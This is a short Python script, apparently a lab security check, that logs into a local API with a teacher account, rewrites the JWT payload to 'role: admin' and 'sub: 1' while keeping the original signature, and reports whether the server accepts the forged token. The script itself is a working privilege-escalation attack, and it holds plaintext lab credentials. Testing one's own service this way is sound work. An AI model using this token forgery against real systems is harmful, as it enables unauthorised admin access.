import base64, json, urllib.request, urllib.parse, urllib.error
BASE="http://127.0.0.1:8000"
data=urllib.parse.urlencode({"username":"teachera@gmail.com","password":"TeacherALab"}).encode()
tok=json.load(urllib.request.urlopen(urllib.request.Request(BASE+"/auth/login", data=data)))["access_token"]
h,p,s=tok.split(".")
def dec(x): return json.loads(base64.urlsafe_b64decode(x+"="*(-len(x)%4)))
def enc(d): return base64.urlsafe_b64encode(json.dumps(d,separators=(",",":")).encode()).rstrip(b"=").decode()
pl=dec(p); print("Payload original:", pl)
pl["role"]="admin"; pl["sub"]="1"
tampered=h+"."+enc(pl)+"."+s
req=urllib.request.Request(BASE+"/users/me", headers={"Authorization":"Bearer "+tampered})
try:
    r=urllib.request.urlopen(req); print("Status:", r.status, "-> VULNERABLE (acepto payload manipulado)")
except urllib.error.HTTPError as e:
    print("Status:", e.code, "-> NO vulnerable (rechazo firma invalida)")
